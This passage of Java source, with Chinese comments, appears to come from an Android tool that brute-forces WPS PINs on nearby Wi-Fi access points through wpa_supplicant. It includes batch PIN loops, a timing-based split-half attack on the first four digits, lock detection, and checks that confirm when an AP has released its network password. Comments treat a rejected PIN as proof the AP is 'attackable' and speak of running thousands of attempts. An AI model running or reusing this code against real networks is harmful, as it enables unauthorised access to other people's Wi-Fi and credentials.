     * 实测本机周边 4 个 AP **全都没有**，也就是说它们都不在配对窗口 ——
     * 这解释了为什么发 PIN 出去只关联 250ms 就被踢。
     */
    static int selectedRegistrar(String ie) {
        String v = wscAttr(ie, 0x1041);
        return v == null || v.length() < 2 ? -1 : hex(v, 0, 2);
    }

    /** Device Password ID（0x1012）：4=PushButton，0=Default，1=User-specified；无则 -1。 */
    static int devicePasswordId(String ie) {
        String v = wscAttr(ie, 0x1012);
        return v == null || v.length() < 4 ? -1 : hex(v, 0, 4);
    }

    static int hex(String s, int off, int n) {
        try {
            return (int) Long.parseLong(s.substring(off, off + n), 16);
        } catch (Throwable t) {
            return -1;
        }
    }

    /**
     * 解析 BSS 输出 → {verdict, methods, device, ssid}；无 WPS 信息返回 null。
     * verdict: PIN_OK（接受外部 PIN）/ NO_PIN（只显示或只按键）/ LOCKED / 未知则 null
     */
    static String[] parseBssCap(String blk) {
        if (blk == null) return null;
        blk = blk.trim();
        if (blk.isEmpty() || blk.startsWith("FAIL") || blk.startsWith("UNKNOWN")) return null;
        String mstr = bssField(blk, "wps_config_methods");
        if (mstr.isEmpty()) return null;
        int mask;
        try {
            mask = (mstr.startsWith("0x") || mstr.startsWith("0X"))
                    ? Integer.parseInt(mstr.substring(2), 16)
                    : Integer.parseInt(mstr);
        } catch (Throwable t) {
            return null;
        }
        String verdict;
        if (apSetupLocked(bssField(blk, "ie"))) {
            verdict = "LOCKED";
        } else if (pinCapable(mask)) {
            verdict = "PIN_OK";
        } else {
            verdict = "NO_PIN";
        }
        String ie = bssField(blk, "ie");
        int sel = selectedRegistrar(ie);
        int dpid = devicePasswordId(ie);
        return new String[]{verdict, mstr, bssField(blk, "wps_device_name"),
                bssField(blk, "ssid"), String.valueOf(sel), String.valueOf(dpid)};
    }

    /** 单个 BSSID 的能力画像（App 侧补查用）。 */
    static void wpsInfo(String bssid) {
        Conn c = null;
        try {
            c = new Conn();
            String blk = c.cmd("BSS " + bssid);
            // 2026-11-09（P0-1 根因）：区分「读取失败」与「确实没有 WPS」。
            // 修复前两者都打 WPS_VERDICT=NO_WPS —— 于是"没读到"被 UI 呈现成
            // "该 AP 没有 WPS"，属于把未知当否定。
            boolean readOk = blk != null && !blk.trim().isEmpty()
                    && !blk.startsWith("FAIL") && !blk.startsWith("UNKNOWN");
            String[] cap = parseBssCap(blk);
            if (cap == null) {
                System.out.println("WPS_BSSID=" + bssid);
                if (!readOk) {
                    System.out.println("WPS_READ=FAILED");
                    System.out.println("WPS_VERDICT=UNKNOWN");   // 读不到 → 未知
                } else {
                    String ie0 = bssField(blk, "ie");
                    boolean wpsIe = ie0 != null && ie0.toLowerCase().contains("0050f204");
                    System.out.println("WPS_READ=OK");
                    System.out.println("WPS_IE=" + enc(ie0 == null ? "" : ie0));
                    // BSS 读到了、但既无 wps_config_methods 也无 WPS IE → 才算"确实没有"
                    System.out.println("WPS_VERDICT=" + (wpsIe ? "UNKNOWN" : "NO_WPS"));
                }
                System.out.println("WPS_OK=0");
                return;
            }
            System.out.println("WPS_READ=OK");
            int mask = 0;
            try {
                mask = cap[1].startsWith("0x") || cap[1].startsWith("0X")
                        ? Integer.parseInt(cap[1].substring(2), 16) : Integer.parseInt(cap[1]);
            } catch (Throwable ignored) {
            }
            System.out.println("WPS_BSSID=" + bssid);
            System.out.println("WPS_SSID=" + cap[3]);
            System.out.println("WPS_DEV=" + cap[2]);
            System.out.println("WPS_STATE=" + bssField(blk, "wps_state"));
            System.out.println("WPS_METHODS=" + cap[1]);
            System.out.println("WPS_PIN_CAPABLE=" + (pinCapable(mask) ? "1" : "0"));
            System.out.println("WPS_PBC_CAPABLE=" + (((mask & CM_PUSHBUTTON) != 0) ? "1" : "0"));
            String ie = bssField(blk, "ie");
            String[] cap2 = parseBssCap(blk);
            System.out.println("WPS_LOCKED=" + (apSetupLocked(ie) ? "1" : "0"));
            System.out.println("WPS_SEL_REG=" + (cap2 != null && cap2.length > 4 ? cap2[4] : "-1"));
            System.out.println("WPS_DEV_PWD_ID=" + (cap2 != null && cap2.length > 5 ? cap2[5] : "-1"));
            // 2026-11-09：一并输出 AP 的 IE 十六进制串，供 App 侧本地解析（双通道之通道 B）
            System.out.println("WPS_IE=" + enc(field(blk, "ie")));
            System.out.println("WPS_VERDICT=" + cap[0]);
            System.out.println("WPS_OK=1");
        } catch (Throwable t) {
            System.out.println("WPS_BSSID=" + bssid);
            System.out.println("WPS_READ=FAILED");
            System.out.println("WPS_VERDICT=UNKNOWN");   // 异常 ≠ 没有 WPS
            System.out.println("WPS_OK=0");
            System.out.println("ERROR=" + t);
        } finally {
            if (c != null) c.close();
        }
    }

    // ---------------- 诊断探针 ----------------

    /**
     * 挂上 supplicant 事件流的同时发一次 WPS_PIN，把「事件 + 状态变化」
     * 按毫秒时间戳打出来。
     *
     * 存在的理由：轮询状态只能看到「关联了几毫秒」，看不到 AP 用什么理由
     * 拒的（ASSOC-REJECT 的 status_code、WPS-FAIL 的原因）。而一次尝试
     * 每次都要等满 20 秒窗口，正是因为不看事件 —— 其实一秒内就已经失败了。
     */
    static void probe(String bssid, String pin, int sec) {
        Conn ev = null, cl = null;
        try {
            ev = new Conn();
            ev.cmd("ATTACH");           // 该连接此后只收事件
            cl = new Conn();            // 另一个连接发命令

            long t0 = System.currentTimeMillis();
            System.out.println("PROBE_START bssid=" + bssid + " pin=" + pin + " sec=" + sec);
            System.out.println("[0ms] BEFORE=" + field(cl.cmd("STATUS"), "wpa_state"));
            String r = cl.cmd("WPS_PIN " + bssid + " " + pin);
            System.out.println("[" + (System.currentTimeMillis() - t0) + "ms] WPS_PIN_REPLY=" + oneLine(r));

            long lastStat = 0;
            while (System.currentTimeMillis() - t0 < sec * 1000L) {
                String e = ev.read();
                if (e != null && !e.isEmpty()) {
                    for (String ln : e.split("\n")) {
                        ln = ln.trim();
                        if (!ln.isEmpty()) {
                            System.out.println("[" + (System.currentTimeMillis() - t0) + "ms] EVT " + ln);
                        }
                    }
                }
                if (System.currentTimeMillis() - lastStat >= 500) {
                    lastStat = System.currentTimeMillis();
                    String st = cl.cmd("STATUS");
                    System.out.println("[" + (System.currentTimeMillis() - t0) + "ms] STATE="
                            + field(st, "wpa_state")
                            + " id=" + field(st, "id")
                            + " ssid=" + field(st, "ssid")
                            + " km=" + field(st, "key_mgmt"));
                }
            }
            System.out.println("PROBE_END");
        } catch (Throwable t) {
            System.out.println("ERROR=" + t);
        } finally {
            if (ev != null) ev.close();
            if (cl != null) cl.close();
        }
    }

    // ---------------- 命令 ----------------

    static void raw(String cmd) {
        Conn c = null;
        try {
            c = new Conn();
            System.out.println("CMD=" + cmd);
            System.out.println("REPLY=" + oneLine(c.cmd(cmd)));
        } catch (Throwable t) {
            System.out.println("ERROR=" + t);
        } finally {
            if (c != null) c.close();
        }
    }

    /** 单次 WPS PIN 尝试（targetSsid 用于归属判定，可空）。 */
    static void tryOne(String bssid, String pin, int timeoutSec, String targetSsid) {
        Conn c = null;
        try {
            c = new Conn();
            Stats st = runOne(c, bssid, pin, timeoutSec, targetSsid);
            System.out.println("PIN=" + pin);
            System.out.println("RESULT=" + st.result);
            System.out.println("ELAPSED_MS=" + st.elapsedMs);
            System.out.println("ASSOC_COUNT=" + st.assocCount);
            System.out.println("MAX_ASSOC_MS=" + st.maxAssocMs);
            System.out.println("WPS_SESSION=" + (st.sawWpsSession ? "1" : "0"));
            System.out.println("LOG_KIND=" + st.logKind);
            System.out.println("M2D_TO_END_MS=" + st.m2dToEndMs);
            System.out.println("AP_LOCKED=" + st.apLocked);
            // 命中证据：全部回传 App（修复前这三个字段只在单条路径打印，App 也不解析，
            // 等于「采集了但不进证据体系」）。值一律 URL 编码，避免 SSID 带空格。
            System.out.println("HIT_VERDICT=" + enc(st.hitVerdict));
            System.out.println("HIT_WHY=" + enc(st.hitWhy));
            System.out.println("HIT_FACTS=" + enc(st.hitFacts));
            System.out.println("HIT_SSID=" + enc(st.hitSsid));
            System.out.println("HIT_BSSID=" + enc(st.hitBssid));
            System.out.println("HIT_IP=" + enc(st.hitIp));
            System.out.println("HIT_CONFIRM=" + st.hitConfirm);
            System.out.println("HIT_NETID=" + st.hitNetId);
            System.out.println("HIT_BASE_NETID=" + st.baseNetId);
            System.out.println("HIT_TARGET_SSID=" + enc(st.targetSsid));
            System.out.println("HIT_TERMINAL=" + (st.sawWpsTerminalSuccess ? "1" : "0"));
            System.out.println("HIT_CREDMATCH=" + (st.credentialMatchesPin ? "1" : "0"));
            System.out.println("HIT_CREDPRE=" + (st.credentialPreexisting ? "1" : "0"));
            System.out.println("LOG_TEXT=" + st.logText);
        } catch (Throwable t) {
            System.out.println("RESULT=ERROR");
            System.out.println("ERROR=" + t);
        } finally {
            if (c != null) c.close();
        }
    }

    /**
     * 批量尝试，减少 app_process 启动开销。
     * 命中即停，剩余 PIN 由 App 侧下次续跑。
     */
    static void batch(String bssid, String[] pins, int perTrySec, int totalSecBudget) {
        batch(bssid, pins, perTrySec, totalSecBudget, "");
    }

    /**
     * 批量尝试，减少 app_process 启动开销。
     *
     * <p>命中（协议确认）即停，剩余 PIN 由 App 侧下次续跑。
     * 「疑似命中」（SUCCESS_UNVERIFIED）**不停** —— 那只是证据不足，
     * 停下来会让真正的命中被永久跳过；它只作为证据被记下来。
     *
     * <p>每条 PIN 之后紧跟一行 {@code HIT …} 证据行（值 URL 编码）。
     * 校验位不合法的候选也会输出 {@code RESULT=SKIPPED_INVALID}：
     * App 侧据此把「处理过的条数」和「请求的条数」对齐，
     * 不能再出现「请求 5 条、实际跑 3 条，游标却推 5」。
     */
    static void batch(String bssid, String[] pins, int perTrySec, int totalSecBudget,
                      String targetSsid) {
        Conn c = null;
        EventReader ev = null;
        long budgetStart = System.currentTimeMillis();
        int hit = 0;
        try {
            c = new Conn();
            /* 1.9.102：整批共用一个事件读端（每轮 ATTACH 太贵，
             * 且 ATTACH 只推后续事件，复用不会串数据 —— runOne 会自己打标记）。 */
            try {
                ev = new EventReader();
            } catch (Throwable t) {
                System.out.println("EVENT_TAP=none reason=" + t);
            }
            System.out.println("BATCH_START=" + pins.length);
            // 2026-11-09（P0-2 根因）：批量模式此前**从不 flush** —— stdout 是管道时
            // 会被缓冲，App 侧读不到任何行，于是"停止"要等整批跑完才可能生效
            // （实测 STOPPING 后仍跑完 5 个候选 ≈72s）。逐条 flush 后，App 读到此行
            // 即会检查 isCancelled() 并 destroy 本进程，实现"当条结束即停"。
            System.out.flush();
            for (String pin : pins) {
                pin = pin.trim();
                if (pin.isEmpty()) continue;
                // 校验位不合法的 PIN 一定会被 AP 直接拒，别浪费一次尝试额度；
                // 但必须如实上报「这条被处理过了」，否则 App 侧的记账会错位。
                if (!WpsPins.valid(pin)) {
                    System.out.println("PIN=" + pin + " RESULT=SKIPPED_INVALID");
                    continue;
                }
                if (System.currentTimeMillis() - budgetStart > totalSecBudget * 1000L) {
                    System.out.println("BUDGET=exhausted");
                    break;
                }
                Stats st = runOne(c, bssid, pin, perTrySec, targetSsid, ev);
                System.out.println("PIN=" + pin + " RESULT=" + st.result
                        + " ELAPSED_MS=" + st.elapsedMs
                        + " ASSOC_COUNT=" + st.assocCount
                        + " MAX_ASSOC_MS=" + st.maxAssocMs
                        + " WPS_SESSION=" + (st.sawWpsSession ? "1" : "0")
                        + " LOG_KIND=" + st.logKind
                        + " M2D_MS=" + st.m2dToEndMs
                        + " LOCKED=" + st.apLocked
                        /* 1.9.102：事件流证据（EV_*）与「协议消息可读性」。
                         * 页面据 EV_READ 决定拆半是否还能承诺。 */
                        + " EV_READ=" + st.evReadability
                        + " EV_M2D=" + (st.evM2D ? "1" : "0")
                        + " EV_AFTER=" + (st.evAfterM2D ? "1" : "0")
                        + " EV_TERM=" + (st.evTerminal ? "1" : "0")
                        + " EV_FAIL=" + (st.evFail ? ("m" + st.evFailMsg + "e" + st.evFailConfigError) : "0")
                        + " BUSY_RETRY=" + st.busyRecovered
                        /* 接管模式的协议结论（1.9.103）。PROTO 是权威判据名，
                         * H1/H2 是 E-Hash 校验结论（+1 对 / -1 错 / 0 未做）。 */
                        + (st.protoVerdict.isEmpty() ? ""
                           : " PROTO=" + st.protoVerdict
                             + " H1=" + st.protoHash1 + " H2=" + st.protoHash2
                             + " FAILED=" + (st.protoFailed ? 1 : 0)
                             + " FMSG=" + st.protoFailMsg + " FCFG=" + st.protoFailCfg));
                /* 2026-12-03（P0 修复）：证据行**无条件输出**。
                 *
                 * 旧写法是 `if (!st.hitVerdict.isEmpty())`，于是 SUCCESS 但判词
                 * 为空时 App 侧拿到的 hitVerdict 仍是默认 ""，随后被
                 * `noEvidence` 当成命中。现在两个问题一起堵：
                 *   ① helper 侧总是把判词（哪怕是空串）显式回传，
                 *      App 侧就能区分「没判词」与「没收到证据行」；
                 *   ② App 侧改为 fail-closed（见 WpsEngine.observe）。
                 *
                 * 保留 SUCCESS 但判词为空时也输出，是为了让 App 侧能记
                 * evidenceMissingCount，而不是静默丢一次尝试。 */
                System.out.println(evidenceLine(st, pin));
                System.out.flush();      // 每条候选后立即上报，供 App 侧取消判定
                if ("SUCCESS".equals(st.result)) {
                    hit = 1;
                    break;
                }
                /* 1.9.103：接管模式下「本次结论已经终局且不允许继续」时立刻收工。
                 *
                 * 最典型的是 ABORT_AFTER_M2D（AP 不接受外部 PIN）与 AP_LOCKED：
                 * 继续跑 12000 次不但没用，还会把 AP 越打越锁。
                 * 这一条直接决定「十秒给结论」还是「白跑一百小时」。 */
                if (!st.protoVerdict.isEmpty() && st.protoTerminal) {
                    WpsProtoLog.Verdict v;
                    try {
                        v = WpsProtoLog.Verdict.valueOf(st.protoVerdict);
                    } catch (Throwable t) {
                        v = null;
                    }
                    if (v != null && (v == WpsProtoLog.Verdict.ABORT_AFTER_M2D
                            || v == WpsProtoLog.Verdict.AP_LOCKED)) {
                        System.out.println("EARLY_STOP=" + v.name());
                        System.out.flush();
                        break;
                    }
                }
            }
            System.out.println("BATCH_END HIT=" + hit);
        } catch (Throwable t) {
            System.out.println("BATCH_END HIT=" + hit + " ERROR=" + t);
        } finally {
            if (ev != null) ev.close();
            if (c != null) c.close();
        }
    }

    // ---------------- 单次尝试的核心 ----------------

    static final class Stats {
        String result = "TIMEOUT";
        long elapsedMs;
        int assocCount;
        long maxAssocMs;
        /** 是否建立过 km=WPS 的关联 —— 「AP 真的在跟我们配对」的铁证 */
        boolean sawWpsSession;
        /** 是否进过 ASSOCIATING/ASSOCIATED 阶段 */
        boolean sawAssocPhase;
        /** 状态变化次数，用于诊断 */
        int stages;
        /** 本轮 supplicant 日志指纹：NONE / EAP_ONLY / M2D_ONLY / M2D_THEN_MORE ... */
        String logKind = "NONE";
        /* ---- 事件流证据（1.9.102） ----
         * 与 logcat 并列的第二条证据源。本机 logcat 不含 WPS 协议日志，
         * 事件流是唯一可能拿到 M2D / 终局 / FAIL 结构的地方。 */
        /** 本轮事件流里是否见过 WPS-M2D。 */
        boolean evM2D;
        /** M2D 之后是否还有 WPS 消息（M3..M8）—— 前 4 位被接受的直接证据。 */
        boolean evAfterM2D;
        /** 是否见过 WPS-SUCCESS / WPS-CRED-RECEIVED。 */
        boolean evTerminal;
        /** 是否见过 WPS-FAIL。 */
        boolean evFail;
        /** WPS-FAIL 的结构化原因（-1 = 没解析到）。 */
        int evFailMsg = -1;
        int evFailConfigError = -1;
        /** 事件流里是否见过任何 WPS-* 事件（用来判断证据通道是否有效）。 */
        boolean evAnyWps;
        /** 事件通道的可用性结论（READABLE / NOT_OBSERVED / UNKNOWN）。 */
        String evReadability = "UNKNOWN";
        /** FAIL-BUSY 后重试是否成功（-1 = 没遇到）。 */
        int busyRecovered = -1;
        /* ---- 接管模式的协议结论（1.9.103） ---- */
        /** WpsProtoLog.Verdict 名；空 = 没用接管模式。 */
        String protoVerdict = "";
        /** 协议判据是否已可收工（early-fail / 终局）。 */
        boolean protoTerminal;
        /** 前 4 位校验结论：+1 对 / -1 错 / 0 未做（来自 E-Hash1）。 */
        int protoHash1 = 0;
        /** 后 3 位校验结论。 */
        int protoHash2 = 0;
        /** 本次会话是否已明确失败（WPS-FAIL / EAP-Failure）。 */
        boolean protoFailed;
        /** WPS-FAIL 的 msg= 与 config_error=（-1 = 没有）。 */
        int protoFailMsg = -1;
        int protoFailCfg = -1;
        /** 本轮 WPS 相关日志正文（已压平） */
        String logText = "";
        /**
         * 从看到 WPS-M2D 到本轮结束的毫秒数（-1 = 没看到 M2D）。
         * 拆半攻击的时序判据：错 PIN 时这个值稳定在 EAP 重传超时附近（~9500ms）；
         * 一旦前 4 位被接受，AP 会继续回消息，这个值就会明显偏离基线。
         */
        long m2dToEndMs = -1;
        /** 本轮结束时 AP 是否处于 WPS 锁定（beacon 0x1057）：1=已锁 0=未锁 -1=没查到 */
        int apLocked = -1;
        /**
         * 本轮 supplicant 日志里**真的**出现了 WPS-SUCCESS / WPS-M8（2026-12-03 新增）。
         *
         * <p>这是「协议终局成功」的唯一可信来源 —— 比「netId 变了 + 已 COMPLETED」
         * 强得多：后者只能证明「手机连上了某个网」，不能证明「这次 WPS 交换完成了」。
         *
         * <p>为什么只当**增强证据**而不当唯一判据：logcat 在部分 ROM / SELinux 策略下
         * 读不到 wpa_supplicant 的 tag。读不到 ≠ 没发生。所以：
         * <ul>
         *   <li>读到 → 可信等级可升到「已确认」；</li>
         *   <li>读不到 → 保持「待验证」，绝不因此判失败、也绝不假装已确认。</li>
         * </ul>
         */
        boolean sawWpsTerminalSuccess;
        /**
         * 已保存配置里读到的口令**恰好等于本次尝试的 PIN**（2026-12-03）。
         *
         * <p>这是最强的一条证据：AP 只有接受了这个 PIN 才会把口令下发，
         * 而 WPS 下发的口令通常就等于 PIN 本身（或由它派生）。读到了就说明
         * 「本次 PIN 真的被接受」——不是推断，是直接核对。
         *
         * <p>读不到（文件不可读、SSID 对不上、口令被系统加密）时为 false，
         * 保持「待验证」，绝不因此判失败。
         */
        boolean credentialMatchesPin;
        /**
         * 本次尝试**之前**，系统里是否已经存着目标网络的配置（2026-12-03）。
         *
         * <p>这是「同任务关联」的关键：如果任务开始前目标网络就已经有一条
         * 已保存配置，那么「读到的 PSK 恰好等于本次 PIN」可能是**旧配置**，
         * 而不是本次 WPS 下发的。这种情况必须降级，不能算 DIRECT。
         */
        boolean credentialPreexisting;
        /** 命中时 supplicant 报的 SSID / IP（供人工核对，也是「真拿到配置」的证据） */
        String hitSsid = "";
        String hitIp = "";
        /** 命中后二次确认：600ms 后再查一次状态仍为 COMPLETED */
        int hitConfirm = -1;

        // ---- 归属与证据（第二阶段新增） ----
        /** 目标 BSSID / SSID（归属判定的参照物）。 */
        String targetBssid = "";
        String targetSsid = "";
        /** 命中帧里当前连着的 AP 与 netId。 */
        String hitBssid = "";
        int hitNetId = -1;
        /** 发命令前的基线 netId。 */
        int baseNetId = -1;
        /** 判定所用的那一帧（复核帧优先）的状态，供证据复算。 */
        String hitState = "";
        String hitKeyMgmt = "";
        /** 本次是否与**目标**做过 km=WPS 的关联 / 是否只在别的 BSSID 上见过。 */
        boolean sawTargetWpsSession;
        boolean sawWpsSessionElsewhere;
        /** 结论与理由（{@link WpsHitJudge}）。 */
        String hitVerdict = "";
        String hitWhy = "";
        String hitFacts = "";
    }

    // ---------------- 命中证据 ----------------

    /**
     * 600ms 复核帧 → 证据里的 confirm 值。
     *
     * <ul>
     *   <li>{@code 1} 仍 COMPLETED 且非 WPS：命中成立；</li>
     *   <li>{@code 0} 能读到状态但已经不是「已连上、非 WPS」：连接没稳住 → 降级为疑似；</li>
     *   <li>{@code -1} 读不到（空回复 / 异常）：**未知**，不得据此降级。</li>
     * </ul>
     *
     * <p>修复前这里把「读不到」也算成 0；因为当时 confirm 不参与判定，
     * 后果只是日志里多一个 0。现在它进判定，就必须区分「掉了」与「没读到」。
     */
    static int confirmOf(String reply) {
        if (reply == null || reply.trim().isEmpty()) return -1;
        boolean up = "COMPLETED".equals(field(reply, "wpa_state"))
                && !"WPS".equals(field(reply, "key_mgmt"));
        return up ? 1 : 0;
    }

    /** 把已采集的原始事实装进判定输入（判定只在 WpsHitJudge 里做）。 */
    static WpsHitJudge.In evidenceOf(Stats st) {
        WpsHitJudge.In in = new WpsHitJudge.In(
                st.targetBssid, st.targetSsid, st.baseNetId, st.hitNetId,
                st.hitState, st.hitKeyMgmt);
        in.connSsid = st.hitSsid;
        in.connBssid = st.hitBssid;
        in.connIp = st.hitIp;
        in.confirm = st.hitConfirm;
        in.sawTargetWpsSession = st.sawTargetWpsSession;
        in.sawWpsSessionElsewhere = st.sawWpsSessionElsewhere;
        /* 2026-12-03（独立复审修复）：这两条证据此前**没有**传进 evidenceOf，
         * 导致 facts() 里 F_WPS_TERMINAL_SUCCESS 永不产生、命中详情看不到
         * 协议终局与凭据事实。level() 走的是 Session 链路（另有一份），
         * 但 facts 是用户可见的证据摘要，必须一致。 */
        in.sawWpsTerminalSuccess = st.sawWpsTerminalSuccess;
        in.credentialMatchesPin = st.credentialMatchesPin;
        return in;
    }

    /**
     * 批量模式下的证据行（跟在 {@code PIN=…} 行后面）。
     *
     * <p>为什么另起一行：{@code parseBatchLine} 按空白切字段，SSID 里带空格会把
     * 整行切碎。这里所有值先 URL 编码（空格 → +），解析端再解回来。
     */
    static String evidenceLine(Stats st, String pin) {
        StringBuilder sb = new StringBuilder("HIT");
        sb.append(" PIN=").append(enc(pin));
        sb.append(" VERDICT=").append(enc(st.hitVerdict));
        sb.append(" TSSID=").append(enc(st.targetSsid));
        sb.append(" CSSID=").append(enc(st.hitSsid));
        sb.append(" CBSSID=").append(enc(st.hitBssid));
        sb.append(" IP=").append(enc(st.hitIp));
        sb.append(" CID=").append(st.hitNetId);
        sb.append(" BASE=").append(st.baseNetId);
        sb.append(" CONFIRM=").append(st.hitConfirm);
        sb.append(" SESS=").append(st.sawTargetWpsSession ? 1 : 0);
        sb.append(" FACTS=").append(enc(st.hitFacts));
        sb.append(" WHY=").append(enc(st.hitWhy));
        sb.append(" TERM=").append(st.sawWpsTerminalSuccess ? 1 : 0);
        sb.append(" CRED=").append(st.credentialMatchesPin ? 1 : 0);
        return sb.toString();
    }

    /** URL 编码（空格 → +）：保证证据值里绝不出现空白。 */
    static String enc(String v) {
        if (v == null) return "";
        try {
            return java.net.URLEncoder.encode(v, "UTF-8");
        } catch (Throwable t) {
            return "";
        }
    }

    /** {@link #enc} 的逆运算。 */
    static String dec(String v) {
        if (v == null) return "";
        try {
            return java.net.URLDecoder.decode(v, "UTF-8");
        } catch (Throwable t) {
            return "";
        }
    }

    // ---------------- supplicant 日志 ----------------
    //
    // 本机最值钱的信息源。Android 的 supplicant 以 -dd 模式跑，
    // 日志里有 WPS-M2D、CTRL-EVENT-EAP-METHOD (WSC)、WPS-TIMEOUT 这些
    // 通过 ctrl_iface 完全拿不到的内部状态（这个版本的 ATTACH 被禁了）。
    //
    // 对拆半攻击尤其关键：PIN 前 4 位对/错，只体现在「M2D 之后还有没有消息」上。

    /**
     * 本轮日志窗口的**起点锚点**（毫秒）。
     *
     * <h3>2026-10-24 最终审计 P0-3：不再清空全局缓冲</h3>
     * 原来这里是 {@code logcat -c} —— 那是**全局**副作用：把整机所有组件的
     * 日志缓冲一起清掉（用户随后想抓任何现场都没了），而且清空是否成功从不校验。
     * 现在只记一个时刻，读取时用 {@code -t '<时刻>'} 切片：本轮之后的行才要，
     * 别人的日志一条不动。
     */
    private static volatile long logAnchorMs = 0L;

    static void logClear() {
        logAnchorMs = System.currentTimeMillis();
    }

    /**
     * 抓本轮 supplicant 日志，压平成一行。
     *
     * <h3>窗口起点＝时间锚点（不再依赖清空全局缓冲）</h3>
     * {@code logcat -d -s wpa_supplicant:V -t '<MM-DD HH:MM:SS.mmm>'} 只输出该时刻之后的
     * 行（见 {@link Lc}），所以既不用清空全局缓冲，也不会把上一轮的行算进本轮。
     * 锚点缺失（异常路径）时退回旧的「最近 5000 行」，行为与改前一致。
     *
     * 坑：`-t N` 限制的是**过滤前**的原始行数。系统日志刷得很快，
     * 用 `-t 200` 时 wpa_supplicant 的行会被别人的日志挤掉（我踩过，
     * 结果只剩两行 timeout，看着像「AP 没响应」，其实 M2D 一直都有）。
     * 换成时间锚点后这个问题不存在：窗口内该有的行都会在。
     */
    static String logTail() {
        long anchor = logAnchorMs;
        String cmd = anchor > 0
                ? io.github.wlmosv_png.wpaforge.audit.Lc.withSince(
                        "logcat -d -s wpa_supplicant:V", anchor)
                : "logcat -d -s wpa_supplicant:V -t 5000";
        String out = exec(cmd, 8000);
        StringBuilder sb = new StringBuilder();
        if (out != null) {
            for (String ln : out.split("\n")) {
                String t = ln.trim();
                if (t.isEmpty()) continue;
                if (t.contains("WPS") || t.contains("EAP") || t.contains("timed out")
                        || t.contains("Associated with") || t.contains("DISCONNECTED")) {
                    int i = t.indexOf("wpa_supplicant: ");
                    String body = i > 0 ? t.substring(i + 16) : t;
                    String ts = t.length() > 18 ? t.substring(6, 18) : "";
                    sb.append(ts).append(' ').append(body).append(" | ");
                }
            }
        }
        return sb.toString().trim();
    }

    /**
     * 日志指纹。拆半攻击就靠这个判断「前 4 位是否被接受」：
     *   M2D_THEN_MORE = M2D 之后还有 WPS 消息 → 前 4 位对
     *   M2D_ONLY      = M2D 之后静默到超时     → 前 4 位错
     */
    static String logKind(String log) {
        if (log == null || log.isEmpty()) return "NONE";
        int i = log.indexOf("WPS-M2D");
        if (i < 0) {
            return (log.contains("EAP-METHOD") || log.contains("EAP-STARTED"))
                    ? "EAP_ONLY" : "NONE";
        }
        String after = log.substring(i + 7);
        for (String m : new String[]{"WPS-M3", "WPS-M4", "WPS-M5", "WPS-M6",
                "WPS-M7", "WPS-M8", "WPS-NACK", "WPS-SUCCESS", "WPS-FAIL"}) {
            if (after.contains(m)) return "M2D_THEN_MORE";
        }
        return "M2D_ONLY";
    }

    /** 超过这个时间还没进 ASSOCIATING，就当目标不理我们。 */
    static final long NO_ASSOC_GIVEUP_MS = 9000;

    /**
     * 清理 supplicant 里残留的 WPS 状态（1.9.102，P0）。
     *
     * <h3>为什么必须每次尝试后清</h3>
     * {@code WPS_PIN} 在「上一次 WPS 流程还没结束」时返回 {@code FAIL-BUSY}
     * （supplicant 的 wps_pin 处理里 wps 对象非空就直接拒）。历史实现
     * **从不发 WPS_CANCEL**（全仓 0 处调用），于是：
     * <ul>
     *   <li>第一次之后 supplicant 可能仍停在 WPS 状态 → 后续全部 FAIL-BUSY；</li>
     *   <li>真机现象就是「只能试第一条，后面全废」—— 用户看到的是「WPS 不正常」。</li>
     * </ul>
     *
     * <p>失败也不抛出：清理是尽力而为，绝不能因为它打断批量流程。
     *
     * @return true = 命令被接受（回 OK）
     */
    /**
     * 本机 supplicant 是否支持 {@code WPS_CANCEL}（1.9.102 实测结论）。
     *
     * <p>真机（OnePlus PJX110 / ColorOS 15）实测：这个 supplicant 的
     * ctrl_iface **被厂商大幅裁剪** ——
     * <pre>
     *   STATUS / WPS_PIN / BSS / SIGNAL_POLL      → 可用
     *   WPS_CANCEL / WPS_PBC / WPS_REG / DISCONNECT /
     *   RECONNECT / SCAN / PING / LIST_NETWORKS   → "UNKNOWN COMMAND"
     * </pre>
     * 因此「清理 WPS 状态」在本机不可用。把它变成一个**可观测事实**，
     * 而不是每轮白发一条命令、也不是假装清掉了。
     *
     * <p>取值：-1 = 还没试过；1 = 支持；0 = 本机不支持。
     */
    private static volatile int cancelSupported = -1;

    public static boolean wpsCancelSupported() {
        return cancelSupported == 1;
    }

    static boolean wpsCancel(Conn c) {
        if (c == null) return false;
        if (cancelSupported == 0) return false;      // 已确认不支持，不再白发
        try {
            String r = c.cmd("WPS_CANCEL");
            String t = r == null ? "" : r.trim();
            if (t.startsWith("UNKNOWN COMMAND")) {
                cancelSupported = 0;
                System.out.println("CANCEL_SUPPORTED=0 (this supplicant has no WPS_CANCEL)");
                return false;
            }
            boolean ok = t.startsWith("OK");
            if (ok) {
                if (cancelSupported != 1) {
                    cancelSupported = 1;
                    System.out.println("CANCEL_SUPPORTED=1");
                }
            }
            return ok;
        } catch (Throwable t) {
            return false;
        }
    }

    /**
     * 单次尝试的核心。结果分四类（都有真机时序支撑）：
     *
     *   SUCCESS      出现新 netId 且已用非 WPS 的 key_mgmt 连上 —— WPS 落地，拿到口令
     *   REJECTED     进过 km=WPS 的关联后被断开 —— AP 真的在跟我们做 WPS 协商，
     *                只是这个 PIN 不对。**这是「AP 可攻击」的铁证。**
     *   NO_ASSOC     关联上过，但从没进 km=WPS —— 关联被拒
     *   NO_RESPONSE  一直 SCANNING、压根没关联 —— AP 不在配对窗口
     *
     * 实测时序（2026-10-22，本机）：
     *   WIFI-8F65  0ms 发命令 → 6.0s SCANNING → 7.3s ASSOCIATED(km=WPS) → 7.3s 掉回 SCANNING
     *   B201       0ms 发命令 → 6.0s SCANNING → 7.3s ASSOCIATING          → 8.5s 掉回 SCANNING
     *
     * 所以「关联一结束就收工」：每次 7~9 秒，不再死等 20 秒窗口。
     */
    static Stats runOne(Conn c, String bssid, String pin, int timeoutSec) {
        return runOne(c, bssid, pin, timeoutSec, "");
    }

    /**
     * 单次尝试的核心（带目标 SSID）。
     *
     * <p>{@code targetSsid} 只服务于一件事：判定「连上的到底是不是目标」。
     * 留空时退化为「只用 BSSID 归属」，判不出来就记「疑似」而不是「命中」——
     * 宁可少报一次命中，也不能把别人家的网络算成目标的 PIN 命中。
     */
    /** 事件流读端（可空）。1.9.102：把控制接口的事件通道接成第二条证据源。 */
    static final class EventReader {
        final Conn conn;
        final WpsEventTap.Buffer buf = new WpsEventTap.Buffer();
        private volatile boolean running = true;
        private Thread th;

        EventReader() throws Exception {
            conn = new Conn();
            conn.cmd("ATTACH");          // 该连接此后只收事件
